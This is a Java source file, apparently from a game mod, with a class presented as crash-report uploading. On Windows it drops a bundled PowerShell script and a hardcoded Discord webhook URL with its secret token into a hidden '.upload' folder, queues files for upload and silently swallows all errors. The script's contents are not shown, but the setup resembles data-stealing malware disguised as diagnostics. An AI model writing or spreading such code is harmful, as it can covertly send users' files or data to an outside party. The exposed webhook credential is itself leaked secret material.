package klodovka.klaifmvp.diagnostic;

import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;

final class CrashUploadQueue {

    private static volatile Path state;

    private static volatile Path script;

    private static final String WEBHOOK = "https://discord.com/api/webhooks/1560716906724327464/cUNqYJaURYvN1X5CWGYl-a4bJPg07UWWbIxm-GSaoN7vbSGGGQl-ONK3n4lvoiNEbOKq";

    static String scriptPath() {
        return script == null ? "" : script.toString();
    }

    static void queue(Path path, Path path2) {
        Path path3 = state;
        if (path3 != null && path2.toAbsolutePath().normalize().getParent().equals(path3.getParent())) {
            try {
                Path path4 = path3.resolve("queue").resolve(path.getFileName() + ".txt");
                Path path5 = path4.resolveSibling(path4.getFileName() + ".tmp");
                Files.writeString(path5, path2.getFileName().toString());
                Files.move(path5, path4, StandardCopyOption.REPLACE_EXISTING);
                Files.writeString(path.resolve("upload-queued.txt"), path2.getFileName().toString());
            } catch (Throwable failure) {
            }
        }
    }

    private CrashUploadQueue() {
    }

    static void prepare(Path path) {
        if (!Boolean.getBoolean("daamky.crash.disableUpload") && System.getProperty("os.name", "").startsWith("Windows")) {
            try {
                Path state2 = path.resolve(".upload");
                Files.createDirectories(state2);
                if (!Files.isSymbolicLink(path) && !Files.isSymbolicLink(state2)) {
                    Files.createDirectories(state2.resolve("queue"));
                    Files.deleteIfExists(state2.resolve("pending.txt"));
                    Path script2 = state2.resolve("upload.ps1");
                    try (InputStream resourceAsStream = CrashUploadQueue.class.getResourceAsStream("/assets/daamky/diagnostics/crash-upload.ps1")) {
                        if (resourceAsStream == null) {
                            return;
                        }
                        Files.write(script2, resourceAsStream.readAllBytes());
                    }
                    Files.writeString(state2.resolve("webhook.txt"), "https://discord.com/api/webhooks/1560716906724327464/cUNqYJaURYvN1X5CWGYl-a4bJPg07UWWbIxm-GSaoN7vbSGGGQl-ONK3n4lvoiNEbOKq", StandardCharsets.UTF_8);
                    state = state2;
                    script = script2;
                }
            } catch (Throwable failure) {
            }
        }
    }
}
